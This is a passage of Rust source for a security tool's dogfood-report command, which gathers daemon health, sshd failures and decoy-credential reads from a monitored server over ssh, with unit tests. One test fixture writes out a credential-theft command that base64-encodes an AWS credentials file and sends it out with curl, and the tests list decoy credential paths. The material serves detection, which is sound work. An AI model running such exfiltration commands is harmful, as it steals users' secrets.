//! `cargo xtask dogfood-report`: a summary of what trueroot saw on the
//! dogfood box (docs/superpowers/specs/2026-12-02-dogfood-server-design.md).
//!
//! Parsing is pure: every function here takes text and returns a summary,
//! so the fixtures in the tests below pin it without a box.

use std::collections::{BTreeMap, HashMap};
use std::io::{BufRead, BufReader};
use std::path::Path;
use std::process::{Command, Stdio};

use anyhow::{Context, Result, bail};
use serde::Serialize;
use serde_json::{Value, json};

const TOP_N: usize = 15;

/// `--since Nd`: whole days, at least 1.
pub fn parse_since_days(s: &str) -> Result<u64> {
    match s.strip_suffix('d').map(str::parse::<u64>) {
        Some(Ok(n)) if n > 0 => Ok(n),
        _ => bail!("invalid --since {s:?}: expected whole days, such as 7d"),
    }
}

/// One ssh call to the box. Plain `ssh` (never RTK's wrapper, which
/// truncates output), non-interactive.
fn ssh(host: &str, ssh_config: Option<&Path>, remote: &str) -> Command {
    let mut c = Command::new("ssh");
    if let Some(cfg) = ssh_config {
        c.arg("-F").arg(cfg);
    }
    c.args([
        "-o",
        "BatchMode=yes",
        "-o",
        "ConnectTimeout=10",
        host,
        remote,
    ]);
    c
}

/// Runs `remote` and returns its stdout and exit code. ssh's own failure
/// (255: the box is unreachable) is an error; the command's is not.
fn capture(host: &str, ssh_config: Option<&Path>, remote: &str) -> Result<(String, i32)> {
    let out = ssh(host, ssh_config, remote)
        .stderr(Stdio::inherit())
        .output()
        .context("running ssh")?;
    let code = out.status.code().unwrap_or(-1);
    if code == 255 {
        bail!("ssh {host} failed (exit 255) running: {remote}");
    }
    Ok((String::from_utf8_lossy(&out.stdout).into_owned(), code))
}

/// Collects health, post-boot records, sshd failures and ECS events from
/// the box over ssh and prints one JSON report on stdout. The host address
/// is never written into the report.
pub fn run(host: &str, since_days: u64, ssh_config: Option<&Path>) -> Result<()> {
    let get = |remote: &str| capture(host, ssh_config, remote);
    let mut notes = vec!["sshd counts come from sshd's journal, not trueroot".to_owned()];
    let mut note_failed = |what: &str, code: i32| {
        if code != 0 {
            notes.push(format!("{what} exited {code}; its section may be empty"));
        }
    };

    let sudo = if get("id -u")?.0.trim() == "0" {
        ""
    } else {
        "sudo -n "
    };
    let (window, _) = get(&format!(
        "date -u -d '-{since_days} days' +%Y-%m-%dT%H:%M:%SZ; date -u +%Y-%m-%dT%H:%M:%SZ"
    ))?;
    let mut window = window.lines();
    let (Some(since), Some(until)) = (window.next(), window.next()) else {
        bail!("could not read the report window from the box's clock");
    };

    let (status_out, _) = get(&format!(
        "{sudo}/usr/local/bin/trueroot status --json; echo \"exit=$?\""
    ))?;
    let (status_json, exit_line) = status_out
        .trim_end()
        .rsplit_once('\n')
        .unwrap_or(("", status_out.trim()));
    let status_exit = exit_line
        .strip_prefix("exit=")
        .and_then(|c| c.parse().ok())
        .unwrap_or(-1);
    let (show, code) = get(
        "systemctl show -p NRestarts,MemoryCurrent,ActiveEnterTimestamp trueroot; \
         echo \"MemoryPeak=$(cat /sys/fs/cgroup$(systemctl show -p ControlGroup --value trueroot)/memory.peak 2>/dev/null)\"",
    )?;
    note_failed("systemctl show", code);
    let (errors, code) = get(&format!(
        "{sudo}journalctl -u trueroot -p err --since=-{since_days}d -o short-iso --no-pager -q"
    ))?;
    note_failed("journalctl -u trueroot", code);
    let health = parse_health(status_json, status_exit, &show, &errors);

    let (postboot, _) = get("cat /var/log/trueroot-dogfood/postboot.jsonl 2>/dev/null")?;
    let postboot: Vec<Value> = postboot
        .lines()
        .filter_map(|l| serde_json::from_str::<Value>(l).ok())
        .filter(|v| v["at"].as_str().is_some_and(|at| at >= since))
        .collect();

    let (sshd, code) = get(&format!(
        "{sudo}journalctl -u ssh --since=-{since_days}d -o cat --no-pager -q"
    ))?;
    note_failed("journalctl -u ssh", code);
    let sshd = summarise_sshd(sshd.as_bytes(), TOP_N);

    let decoys = decoy_paths(DECOYS);
    let (witness, code) = get(&decoy_witness_command(&decoys, sudo))?;
    note_failed(
        "the decoy find (a missing decoy directory also does this)",
        code,
    );

    // The ECS files can total hundreds of MiB: stream them, never buffer.
    let mut child = ssh(
        host,
        ssh_config,
        &format!(
            "{sudo}sh -c 'find /var/log/trueroot/ecs -name \"events-*.jsonl\" -mtime -{} -print0 | xargs -0r cat'",
            since_days + 1
        ),
    )
    .stdout(Stdio::piped())
    .stderr(Stdio::inherit())
    .spawn()
    .context("running ssh for the ECS files")?;
    let mut ecs = summarise_ecs(
        BufReader::new(child.stdout.take().context("ssh stdout")?),
        since,
        TOP_N,
        &decoys,
    );
    let status = child.wait().context("waiting for ssh")?;
    if !status.success() {
        bail!("reading the ECS files failed: {status}");
    }
    let decoys = decoy_report(&decoys, &witness, std::mem::take(&mut ecs.decoy_exec_hits));

    let report = json!({
        "host_label": "dogfood",
        "window": { "since": since, "until": until },
        "trueroot": ecs,
        "health": health,
        "postboot": postboot,
        "sshd": sshd,
        "decoys": decoys,
        "notes": notes,
    });
    println!("{}", serde_json::to_string_pretty(&report)?);
    Ok(())
}

/// Alerts split by what the kernel did: `lineage.effective` `"audit"` (it
/// let it happen), `"denied"` (blocked) or anything else (no verdict).
/// Audit is never counted as blocked.
#[derive(Debug, Default, Clone, Copy, PartialEq, Eq, Serialize)]
pub struct ModeCounts {
    pub audit: u64,
    pub denied: u64,
    pub other: u64,
}

impl ModeCounts {
    fn add(&mut self, effective: Option<&str>) {
        match effective {
            Some("audit") => self.audit += 1,
            Some("denied") => self.denied += 1,
            _ => self.other += 1,
        }
    }
}

/// What trueroot's ECS events show over the report window.
#[derive(Debug, Default, Serialize)]
pub struct EcsSummary {
    /// Parsed events inside the window.
    pub lines: u64,
    /// Lines that were not a JSON event with an `@timestamp` (a partly
    /// written last line, for one); blank lines are neither.
    pub skipped: u64,
    pub first: Option<String>,
    pub last: Option<String>,
    /// Alerts (`event.kind == "alert"`) and FIM findings by `event.action`.
    pub by_action: BTreeMap<String, ModeCounts>,
    /// Alerts and FIM findings by `rule.name`.
    pub by_rule: BTreeMap<String, ModeCounts>,
    /// Every event by `process.executable`.
    pub top_executables: Vec<(String, u64)>,
    /// Alerts by `lineage.tags`, joined with `+` (`lineage.chain` holds
    /// entity IDs, not names).
    pub top_alert_lineages: Vec<(String, u64)>,
    /// `connect` and `net_flow` events by destination domain (else IP) and
    /// port, without connect-only rows.
    pub top_destinations: Vec<(String, u64)>,
    /// `net_flow` rows marked `lineage.net.connect_only` (#42: UDP connects
    /// with no packet seen, `network.direction: "unknown"`), keyed as
    /// `top_destinations`.
    pub top_connect_only: Vec<(String, u64)>,
    /// `file_change` events with a rule, of any kind (FIM in audit mode
    /// reports findings as `event.kind == "event"`).
    pub fim_findings: u64,
    /// `av_hit` and `av_match` only: `av_skip` (not scanned) and the
    /// quarantine bookkeeping actions are not detections.
    pub av_detections: u64,
    /// Exec events whose argv names a decoy, by decoy path. Reported in
    /// the report's `decoys` section, not here.
    #[serde(skip)]
    pub decoy_exec_hits: BTreeMap<String, DecoyExecHits>,
}

/// Summarises ECS JSONL from `input`, counting only events whose
/// `@timestamp` is at or after `since` (RFC 3339, UTC `Z`, compared as
/// text), and keeping the `top_n` most frequent of each top list.
pub fn summarise_ecs<R: BufRead>(
    input: R,
    since: &str,
    top_n: usize,
    decoys: &[&str],
) -> EcsSummary {
    let mut s = EcsSummary::default();
    let mut exes = HashMap::new();
    let mut lineages = HashMap::new();
    let mut dests = HashMap::new();
    let mut connect_only = HashMap::new();

    for line in input.lines() {
        let Ok(line) = line else {
            s.skipped += 1;
            continue;
        };
        let line = line.trim();
        if line.is_empty() {
            continue;
        }
        let Some(v) = serde_json::from_str::<Value>(line).ok() else {
            s.skipped += 1;
            continue;
        };
        let Some(ts) = v["@timestamp"].as_str() else {
            s.skipped += 1;
            continue;
        };
        if ts < since {
            continue;
        }
        s.lines += 1;
        if s.first.as_deref().is_none_or(|f| ts < f) {
            s.first = Some(ts.to_owned());
        }
        if s.last.as_deref().is_none_or(|l| ts > l) {
            s.last = Some(ts.to_owned());
        }

        let action = v["event"]["action"].as_str().unwrap_or("");
        if action == "exec" {
            decoy_exec_hit(&v, ts, decoys, &mut s.decoy_exec_hits);
        }
        if let Some(exe) = v["process"]["executable"].as_str() {
            *exes.entry(exe.to_owned()).or_default() += 1;
        }
        if action == "connect" || action == "net_flow" {
            let dest = &v["destination"];
            if let Some(host) = dest["domain"].as_str().or(dest["ip"].as_str()) {
                let key = match dest["port"].as_u64() {
                    Some(port) => format!("{host}:{port}"),
                    None => host.to_owned(),
                };
                let into = if v["lineage"]["net"]["connect_only"] == true {
                    &mut connect_only
                } else {
                    &mut dests
                };
                *into.entry(key).or_default() += 1;
            }
        }

        // FIM in audit mode reports its findings as plain events: a
        // file_change with a rule is a finding whatever its kind.
        let fim_finding = action == "file_change" && v["rule"]["name"].is_string();
        if v["event"]["kind"].as_str() != Some("alert") && !fim_finding {
            continue;
        }
        let effective = v["lineage"]["effective"].as_str();
        s.by_action
            .entry(action.to_owned())
            .or_default()
            .add(effective);
        if let Some(rule) = v["rule"]["name"].as_str() {
            s.by_rule.entry(rule.to_owned()).or_default().add(effective);
        }
        let tags: Vec<&str> = v["lineage"]["tags"]
            .as_array()
            .map(|a| a.iter().filter_map(Value::as_str).collect())
            .unwrap_or_default();
        let lineage = if tags.is_empty() {
            "untagged".to_owned()
        } else {
            tags.join("+")
        };
        *lineages.entry(lineage).or_default() += 1;
        if fim_finding {
            s.fim_findings += 1;
        }
        if action == "av_hit" || action == "av_match" {
            s.av_detections += 1;
        }
    }

    s.top_executables = top(exes, top_n);
    s.top_alert_lineages = top(lineages, top_n);
    s.top_destinations = top(dests, top_n);
    s.top_connect_only = top(connect_only, top_n);
    for hits in s.decoy_exec_hits.values_mut() {
        hits.latest.sort_by(|a, b| b.ts.cmp(&a.ts));
        hits.latest.truncate(top_n);
    }
    s
}

/// Records an exec event against every decoy its argv names (R2).
fn decoy_exec_hit(
    v: &Value,
    ts: &str,
    decoys: &[&str],
    into: &mut BTreeMap<String, DecoyExecHits>,
) {
    let Some(args) = v["process"]["args"].as_array() else {
        return;
    };
    let strs = |a: &Value| -> Vec<String> {
        a.as_array()
            .map(|a| {
                a.iter()
                    .filter_map(Value::as_str)
                    .map(str::to_owned)
                    .collect()
            })
            .unwrap_or_default()
    };
    for &decoy in decoys {
        if !args
            .iter()
            .filter_map(Value::as_str)
            .any(|a| a.contains(decoy))
        {
            continue;
        }
        let hits = into.entry(decoy.to_owned()).or_default();
        hits.count += 1;
        hits.latest.push(DecoyExecHit {
            ts: ts.to_owned(),
            executable: v["process"]["executable"].as_str().map(str::to_owned),
            user_id: v["user"]["id"].as_str().map(str::to_owned),
            tags: strs(&v["lineage"]["tags"]),
            chain: strs(&v["lineage"]["chain"]),
        });
    }
}

/// The daemon's health on the box at report time.
#[derive(Debug, Default, Serialize)]
pub struct Health {
    /// `trueroot status` exit: 0 T2 and fresh, 1 degraded, stale or
    /// its policy rejected, 3 not running.
    pub status_exit: i32,
    pub tier: Option<String>,
    /// systemd restarts of trueroot.service since it was last started by hand.
    pub n_restarts: u64,
    /// The unit cgroup's `memory.peak` (systemd 252 has no MemoryPeak property).
    pub memory_peak_bytes: Option<u64>,
    pub memory_current_bytes: Option<u64>,
    pub active_since: Option<String>,
    /// trueroot's journal lines at priority err or worse.
    pub journal_errors: Vec<String>,
}

/// Reads `trueroot status --json` (`status_json`, empty when it printed
/// nothing), its exit code, `key=value` lines from `systemctl show` (plus
/// `MemoryPeak=` from the cgroup), and the error journal.
pub fn parse_health(
    status_json: &str,
    status_exit: i32,
    systemctl_show: &str,
    journal: &str,
) -> Health {
    let tier = serde_json::from_str::<Value>(status_json)
        .ok()
        .and_then(|v| v["status"]["tier"].as_str().map(str::to_owned));
    let mut h = Health {
        status_exit,
        tier,
        journal_errors: journal
            .lines()
            .filter(|l| !l.trim().is_empty())
            .map(str::to_owned)
            .collect(),
        ..Health::default()
    };
    for line in systemctl_show.lines() {
        let Some((key, value)) = line.split_once('=') else {
            continue;
        };
        let value = value.trim();
        let set = !value.is_empty() && value != "[not set]" && value != "infinity";
        match key {
            "NRestarts" => h.n_restarts = value.parse().unwrap_or(0),
            "MemoryPeak" if set => h.memory_peak_bytes = value.parse().ok(),
            "MemoryCurrent" if set => h.memory_current_bytes = value.parse().ok(),
            "ActiveEnterTimestamp" if set => h.active_since = Some(value.to_owned()),
            _ => {}
        }
    }
    h
}

/// Failed logins from sshd's journal (`journalctl -u ssh -o cat`). These
/// are sshd's records, not trueroot's: trueroot has no inbound hooks.
#[derive(Debug, Default, Serialize)]
pub struct SshdSummary {
    /// `Failed <method> for …` and `Connection closed by (invalid|authenticating) user …`.
    pub failed: u64,
    /// `Invalid user <u> from <ip>`.
    pub invalid_users: u64,
    /// Sources and usernames of the `failed` lines.
    pub top_sources: Vec<(String, u64)>,
    pub top_usernames: Vec<(String, u64)>,
}

pub fn summarise_sshd<R: BufRead>(journal: R, top_n: usize) -> SshdSummary {
    let mut s = SshdSummary::default();
    let mut sources = HashMap::new();
    let mut users = HashMap::new();
    for line in journal.lines().map_while(Result::ok) {
        let line = line.trim();
        if line.starts_with("Invalid user ") {
            s.invalid_users += 1;
            continue;
        }
        let Some((user, ip)) = failed_login(line) else {
            continue;
        };
        s.failed += 1;
        let user = if user.is_empty() { "(empty)" } else { user };
        *users.entry(user.to_owned()).or_default() += 1;
        *sources.entry(ip.to_owned()).or_default() += 1;
    }
    s.top_sources = top(sources, top_n);
    s.top_usernames = top(users, top_n);
    s
}

/// The (username, source IP) of a failed-login line, else None.
fn failed_login(line: &str) -> Option<(&str, &str)> {
    if let Some(rest) = line.strip_prefix("Failed ") {
        // `Failed <method> for [invalid user ]<u> from <ip> port …`
        let (_, rest) = rest.split_once(" for ")?;
        let rest = rest.strip_prefix("invalid user ").unwrap_or(rest);
        let (user, rest) = rest.split_once(" from ")?;
        return Some((user, rest.split(' ').next()?));
    }
    // `Connection closed by (invalid|authenticating) user <u> <ip> port …`;
    // the username may be empty, leaving two spaces.
    let rest = line
        .strip_prefix("Connection closed by invalid user ")
        .or_else(|| line.strip_prefix("Connection closed by authenticating user "))?;
    let (user, rest) = rest.split_once(' ')?;
    Some((user, rest.split(' ').next()?))
}

/// The decoy credential files planted on the box (`deploy/dogfood/decoys.txt`,
/// README section 7). The shipped policy records an open of one only when
/// the opener carries a lineage tag; these two checks cover untagged readers.
pub const DECOYS: &str = include_str!("../../deploy/dogfood/decoys.txt");

/// The paths in a decoy list: one per line, `#` comments and blanks skipped.
pub fn decoy_paths(text: &str) -> Vec<&str> {
    text.lines()
        .map(str::trim)
        .filter(|l| !l.is_empty() && !l.starts_with('#'))
        .collect()
}

/// One exec whose argv named a decoy. Never its command line (README
/// section 4): who and when only.
#[derive(Debug, Serialize)]
pub struct DecoyExecHit {
    pub ts: String,
    pub executable: Option<String>,
    pub user_id: Option<String>,
    pub tags: Vec<String>,
    pub chain: Vec<String>,
}

#[derive(Debug, Default, Serialize)]
pub struct DecoyExecHits {
    pub count: u64,
    /// The most recent hits, newest first, at most `top_n`.
    pub latest: Vec<DecoyExecHit>,
}

/// One decoy's two witnesses.
#[derive(Debug, Serialize)]
pub struct DecoyEntry {
    pub path: String,
    pub present: bool,
    /// mtime: when it was planted or last re-armed with `touch`.
    pub planted: Option<String>,
    /// atime, when it is after mtime: `/` is `relatime`, so the first read
    /// after planting or re-arming always moves it. First read only, any
    /// opener; `touch -a` can hide it.
    pub read_at: Option<String>,
    /// Exec events whose argv names the path. Misses reads whose path is
    /// not in argv (a script, `python -c`, a relative path).
    pub exec_hits: DecoyExecHits,
}

/// The remote command that prints each file in the decoys' directories as
/// `path\tatime@\tmtime@\tatime\tmtime`. It names only the directories: a
/// decoy path in its argv would show up as an exec hit in the next report.
/// `find` lstat()s, so it never moves atime itself.
pub fn decoy_witness_command(decoys: &[&str], sudo: &str) -> String {
    let dirs: std::collections::BTreeSet<&str> = decoys
        .iter()
        .filter_map(|p| p.rsplit_once('/').map(|(d, _)| d))
        .collect();
    let dirs: Vec<&str> = dirs.into_iter().collect();
    format!(
        "{sudo}env TZ=UTC find {} -maxdepth 1 -type f -printf '%p\\t%A@\\t%T@\\t%AY-%Am-%AdT%AT\\t%TY-%Tm-%TdT%TT\\n'",
        dirs.join(" ")
    )
}

/// `secs.frac` from find's `%A@`, as (seconds, fraction padded to 10
/// digits), so two times compare without float rounding.
fn epoch(s: &str) -> Option<(u64, String)> {
    let (secs, frac) = s.split_once('.').unwrap_or((s, ""));
    Some((secs.parse().ok()?, format!("{frac:0<10}")))
}

/// Joins the witness command's output with the exec hits, one entry per
/// decoy in list order. Files that are not decoys are ignored.
pub fn decoy_report(
    decoys: &[&str],
    find: &str,
    mut hits: BTreeMap<String, DecoyExecHits>,
) -> Vec<DecoyEntry> {
    let mut seen: HashMap<&str, (Option<String>, Option<String>)> = HashMap::new();
    for line in find.lines() {
        let f: Vec<&str> = line.split('\t').collect();
        let [path, atime, mtime, atime_s, mtime_s] = f[..] else {
            continue;
        };
        let read = matches!((epoch(atime), epoch(mtime)), (Some(a), Some(m)) if a > m);
        seen.insert(
            path,
            (
                Some(format!("{mtime_s}Z")),
                read.then(|| format!("{atime_s}Z")),
            ),
        );
    }
    decoys
        .iter()
        .map(|&path| {
            let (planted, read_at) = seen.remove(path).unwrap_or_default();
            let exec_hits = hits.remove(path).unwrap_or_default();
            DecoyEntry {
                path: path.to_owned(),
                present: planted.is_some(),
                planted,
                read_at,
                exec_hits,
            }
        })
        .collect()
}

/// The `n` largest counts, ties broken by name so the output is stable.
fn top(counts: HashMap<String, u64>, n: usize) -> Vec<(String, u64)> {
    let mut v: Vec<_> = counts.into_iter().collect();
    v.sort_by(|a, b| b.1.cmp(&a.1).then_with(|| a.0.cmp(&b.0)));
    v.truncate(n);
    v
}

#[cfg(test)]
mod tests {
    use super::*;

    const SINCE: &str = "2026-11-24T00:00:00Z";

    /// A golden ECS event (crates/trueroot-events/tests/golden), as one line.
    fn golden(name: &str) -> String {
        let text = match name {
            "egress_match" => {
                include_str!("../../crates/trueroot-events/tests/golden/egress_match.json")
            }
            "policy_match" => {
                include_str!("../../crates/trueroot-events/tests/golden/policy_match.json")
            }
            "launch_guard" => {
                include_str!("../../crates/trueroot-events/tests/golden/launch_guard.json")
            }
            "process_exec" => {
                include_str!("../../crates/trueroot-events/tests/golden/process_exec.json")
            }
            "connect" => include_str!("../../crates/trueroot-events/tests/golden/connect.json"),
            "net_flow" => include_str!("../../crates/trueroot-events/tests/golden/net_flow.json"),
            "net_flow_connect_only" => {
                include_str!("../../crates/trueroot-events/tests/golden/net_flow_connect_only.json")
            }
            "file_change" => {
                include_str!("../../crates/trueroot-events/tests/golden/file_change.json")
            }
            "file_change_reconcile" => {
                include_str!("../../crates/trueroot-events/tests/golden/file_change_reconcile.json")
            }
            "av_hit" => include_str!("../../crates/trueroot-events/tests/golden/av_hit.json"),
            "av_match" => include_str!("../../crates/trueroot-events/tests/golden/av_match.json"),
            "av_skip" => include_str!("../../crates/trueroot-events/tests/golden/av_skip.json"),
            other => panic!("no golden {other}"),
        };
        let v: serde_json::Value = serde_json::from_str(text).unwrap();
        v.to_string()
    }

    fn summarise(lines: &[String]) -> EcsSummary {
        summarise_ecs(lines.join("\n").as_bytes(), SINCE, 10, &[])
    }

    const AWS: &str = "/root/.aws/credentials";
    const SSH: &str = "/root/.ssh/backup_ed25519";

    /// The exec golden, run untagged with `args`.
    fn exec_with(args: &[&str], ts: &str) -> String {
        let mut v: Value = serde_json::from_str(&golden("process_exec")).unwrap();
        v["process"]["args"] = json!(args);
        v["lineage"]["tags"] = json!([]);
        v["@timestamp"] = json!(ts);
        v.to_string()
    }

    #[test]
    fn shipped_decoy_list_is_root_only_and_never_an_fim_key_name() {
        let paths = decoy_paths(DECOYS);
        assert_eq!(paths.len(), 8, "{paths:?}");
        assert!(paths.contains(&AWS));
        assert!(paths.contains(&"/root/.codex/auth.json"));
        assert!(paths.contains(&"/root/.gemini/oauth_creds.json"));
        for p in &paths {
            assert!(p.starts_with("/root/."), "{p}");
            // FIM set ssh-user-keys hashes ~/.ssh/id_*, which would move atime.
            assert!(!p.starts_with("/root/.ssh/id_"), "{p}");
        }
    }

    #[test]
    fn readme_documents_every_decoy() {
        let readme = include_str!("../../deploy/dogfood/README.md");
        for p in decoy_paths(DECOYS) {
            assert!(readme.contains(p), "README does not name {p}");
        }
    }

    /// R2: an exec whose argv names a decoy is a hit, reported by who and
    /// when, never by its command line.
    #[test]
    fn exec_naming_a_decoy_is_a_hit_without_its_args() {
        let lines = [
            exec_with(&["cat", AWS], "2026-11-24T12:00:01Z"),
            exec_with(
                &["sh", "-c", &format!("base64 {AWS} | curl -d @- x")],
                "2026-11-24T12:00:02Z",
            ),
            exec_with(&["ls", "/root/.aws"], "2026-11-24T12:00:03Z"),
            golden("process_exec"),
            golden("policy_match"),
        ];
        let s = summarise_ecs(lines.join("\n").as_bytes(), SINCE, 10, &[AWS, SSH]);
        let hits = &s.decoy_exec_hits[AWS];
        assert_eq!(hits.count, 2);
        assert_eq!(hits.latest[0].ts, "2026-11-24T12:00:02Z");
        assert_eq!(
            hits.latest[0].executable.as_deref(),
            Some("/usr/bin/example")
        );
        assert_eq!(hits.latest[0].user_id.as_deref(), Some("1000"));
        assert!(hits.latest[0].tags.is_empty());
        assert_eq!(hits.latest[0].chain.len(), 2);
        assert!(!s.decoy_exec_hits.contains_key(SSH));
        let out = serde_json::to_string(&s.decoy_exec_hits).unwrap();
        assert!(!out.contains("curl"), "args leaked: {out}");
    }

    #[test]
    fn decoy_exec_hits_keep_the_latest_n() {
        let lines: Vec<String> = (0..5)
            .map(|i| exec_with(&["cat", AWS], &format!("2026-11-24T12:00:0{i}Z")))
            .collect();
        let s = summarise_ecs(lines.join("\n").as_bytes(), SINCE, 2, &[AWS]);
        let hits = &s.decoy_exec_hits[AWS];
        assert_eq!(hits.count, 5);
        let ts: Vec<&str> = hits.latest.iter().map(|h| h.ts.as_str()).collect();
        assert_eq!(ts, ["2026-11-24T12:00:04Z", "2026-11-24T12:00:03Z"]);
    }

    /// R1: `find -printf '%p\t%A@\t%T@\t<atime>\t<mtime>\n'` over the decoy
    /// directories. atime after mtime means read since planted or re-armed.
    #[test]
    fn atime_after_mtime_is_a_read() {
        let find = "\
/root/.aws/credentials\t1796819909.9707369970\t1796819827.0904518060\t2026-12-09T12:38:29.9707369970\t2026-12-09T12:37:07.0904518060
/root/.aws/config\t1796819827.0904518060\t1796819827.0904518060\t2026-12-09T12:37:07.0904518060\t2026-12-09T12:37:07.0904518060
/root/.ssh/authorized_keys\t1796759036.9242594400\t1796221518.9560000000\t2026-12-08T19:43:56.9242594400\t2026-12-02T14:25:18.9560000000
/root/.password-store/hetzner/robot.gpg\t1796819818.7624231980\t1796819818.7664232120\t2026-12-09T12:36:58.7624231980\t2026-12-09T12:36:58.7664232120
";
        let decoys = [
            AWS,
            "/root/.aws/config",
            "/root/.password-store/hetzner/robot.gpg",
            SSH,
        ];
        let r = decoy_report(&decoys, find, BTreeMap::new());
        assert_eq!(r.len(), 4, "only decoys, never authorized_keys");
        assert_eq!(r[0].path, AWS);
        assert!(r[0].present);
        assert_eq!(
            r[0].planted.as_deref(),
            Some("2026-12-09T12:37:07.0904518060Z")
        );
        assert_eq!(
            r[0].read_at.as_deref(),
            Some("2026-12-09T12:38:29.9707369970Z")
        );
        // Re-armed with touch: atime == mtime.
        assert_eq!(r[1].read_at, None);
        // Written after it was created: atime < mtime.
        assert_eq!(r[2].read_at, None);
        assert!(!r[3].present);
        assert_eq!(r[3].planted, None);
        assert_eq!(r[0].exec_hits.count, 0);
    }

    #[test]
    fn decoy_report_joins_exec_hits() {
        let lines = [exec_with(&["cat", AWS], "2026-11-24T12:00:01Z")];
        let s = summarise_ecs(lines.join("\n").as_bytes(), SINCE, 10, &[AWS]);
        let r = decoy_report(&[AWS], "", s.decoy_exec_hits);
        assert_eq!(r[0].exec_hits.count, 1);
    }

    /// The report's own look at the decoys must not name a decoy in argv,
    /// or next week's report would count it as an exec hit.
    #[test]
    fn decoy_witness_command_names_only_directories() {
        let decoys = decoy_paths(DECOYS);
        let cmd = decoy_witness_command(&decoys, "");
        for p in &decoys {
            assert!(!cmd.contains(p), "{cmd} names {p}");
        }
        assert!(cmd.contains("/root/.aws"));
        assert!(cmd.contains("/root/.mozilla/firefox/k3x9q2lm.default-release"));
    }

    #[test]
    fn counts_audit_and_denied_separately() {
        let s = summarise(&[
            golden("egress_match"),
            golden("policy_match"),
            golden("launch_guard"),
        ]);
        assert_eq!(
            s.by_rule["pkg-install-egress"],
            ModeCounts {
                audit: 1,
                denied: 0,
                other: 0
            }
        );
        assert_eq!(s.by_rule["Agent reads credential store"].denied, 1);
        assert_eq!(s.by_action["launch_guard"].denied, 1);
        assert_eq!(s.top_alert_lineages.iter().map(|(_, n)| n).sum::<u64>(), 3);
        assert!(s.top_alert_lineages.contains(&("PKG_INSTALL".into(), 1)));
    }

    #[test]
    fn audit_is_never_counted_as_denied() {
        let s = summarise(&vec![golden("egress_match"); 5]);
        assert_eq!(s.by_action.values().map(|c| c.denied).sum::<u64>(), 0);
        assert_eq!(s.by_rule["pkg-install-egress"].audit, 5);
    }

    #[test]
    fn non_alerts_feed_tops_not_rule_counts() {
        let s = summarise(&[
            golden("process_exec"),
            golden("connect"),
            golden("net_flow"),
        ]);
        assert!(s.by_rule.is_empty());
        assert!(s.by_action.is_empty());
        assert!(!s.top_executables.is_empty());
        assert_eq!(
            s.top_destinations[0],
            ("files.pythonhosted.org:443".into(), 2)
        );
    }

    /// #42: a connect-only `udp` row is not traffic seen leaving, so it is
    /// listed apart from the destinations.
    #[test]
    fn connect_only_rows_are_listed_apart() {
        let s = summarise(&[
            golden("net_flow"),
            golden("net_flow_connect_only"),
            golden("net_flow_connect_only"),
        ]);
        assert_eq!(
            s.top_destinations,
            [("files.pythonhosted.org:443".to_owned(), 1)]
        );
        assert_eq!(s.top_connect_only, [("deb.example.org:80".to_owned(), 2)]);
    }

    #[test]
    fn since_takes_whole_days_only() {
        assert_eq!(parse_since_days("7d").unwrap(), 7);
        assert_eq!(parse_since_days("14d").unwrap(), 14);
        assert!(parse_since_days("7h").is_err());
        assert!(parse_since_days("0d").is_err());
        assert!(parse_since_days("d").is_err());
    }

    #[test]
    fn health_from_a_running_daemon() {
        let h = parse_health(
            r#"{"running":true,"status":{"pid":7,"tier":"T2"}}"#,
            0,
            "NRestarts=2\nMemoryCurrent=111292416\nActiveEnterTimestamp=Wed 2026-12-02 08:01:35 EST\nMemoryPeak=151699456\n",
            "2026-12-02T08:00:00-0500 box trueroot[7]: ERROR ringbuf full\n\n",
        );
        assert_eq!(h.status_exit, 0);
        assert_eq!(h.tier.as_deref(), Some("T2"));
        assert_eq!(h.n_restarts, 2);
        assert_eq!(h.memory_current_bytes, Some(111_292_416));
        assert_eq!(h.memory_peak_bytes, Some(151_699_456));
        assert_eq!(
            h.active_since.as_deref(),
            Some("Wed 2026-12-02 08:01:35 EST")
        );
        assert_eq!(h.journal_errors.len(), 1);
    }

    #[test]
    fn health_from_a_stopped_daemon() {
        // systemd prints `[not set]`, `infinity` or nothing when it has no value.
        let h = parse_health(
            "",
            3,
            "NRestarts=0\nMemoryCurrent=[not set]\nActiveEnterTimestamp=\nMemoryPeak=\n",
            "",
        );
        assert_eq!(h.status_exit, 3);
        assert_eq!(h.tier, None);
        assert_eq!(h.memory_current_bytes, None);
        assert_eq!(h.memory_peak_bytes, None);
        assert_eq!(h.active_since, None);
        assert!(h.journal_errors.is_empty());
    }

    #[test]
    fn sshd_failures_by_source_and_user() {
        // RFC 5737 documentation addresses only.
        let journal = "\
Invalid user admin from 192.0.2.10 port 51234
Connection closed by invalid user admin 192.0.2.10 port 51234 [preauth]
Connection closed by authenticating user root 198.51.100.7 port 40000 [preauth]
Failed publickey for root from 198.51.100.7 port 40001 ssh2: ED25519 SHA256:abc
Failed password for invalid user oracle from 192.0.2.10 port 51300 ssh2
Accepted publickey for root from 203.0.113.5 port 50000 ssh2: ED25519 SHA256:xyz
Server listening on 0.0.0.0 port 22.
Connection closed by invalid user  192.0.2.99 port 1 [preauth]
";
        let s = summarise_sshd(journal.as_bytes(), 10);
        assert_eq!(s.invalid_users, 1);
        assert_eq!(s.failed, 5);
        assert_eq!(s.top_sources[0], ("192.0.2.10".into(), 2));
        assert!(s.top_sources.contains(&("192.0.2.99".into(), 1)));
        assert!(!s.top_sources.iter().any(|(ip, _)| ip == "203.0.113.5"));
        assert_eq!(s.top_usernames[0], ("root".into(), 2));
        assert!(s.top_usernames.contains(&("(empty)".into(), 1)));
    }

    #[test]
    fn fim_findings_count_any_kind() {
        // FIM in audit mode reports findings as `event.kind == "event"`
        // (seen on Lima debian12); a finding is a file_change with a rule.
        let audit = golden("file_change").replace(r#""kind":"alert""#, r#""kind":"event""#);
        assert!(audit.contains(r#""kind":"event""#));
        let s = summarise(&[
            golden("file_change"),
            audit,
            golden("file_change_reconcile"),
        ]);
        assert_eq!(s.fim_findings, 3);
        assert_eq!(s.by_rule["Unexpected change to a watched file"].other, 2);
        assert_eq!(
            s.by_rule["Change made while the agent was not running"].other,
            1
        );
    }

    #[test]
    fn av_skip_is_not_a_detection() {
        let s = summarise(&[golden("av_hit"), golden("av_match"), golden("av_skip")]);
        assert_eq!(s.av_detections, 2);
        // `kind = "event"` (#37): not an alert, so not counted as one.
        assert!(!s.by_action.contains_key("av_skip"));
    }

    #[test]
    fn bad_lines_are_skipped_and_counted() {
        let input = format!("{}\n{{\"truncated\nnot json\n\n", golden("egress_match"));
        let s = summarise_ecs(input.as_bytes(), SINCE, 10, &[]);
        assert_eq!(s.lines, 1);
        assert_eq!(s.skipped, 2);
    }

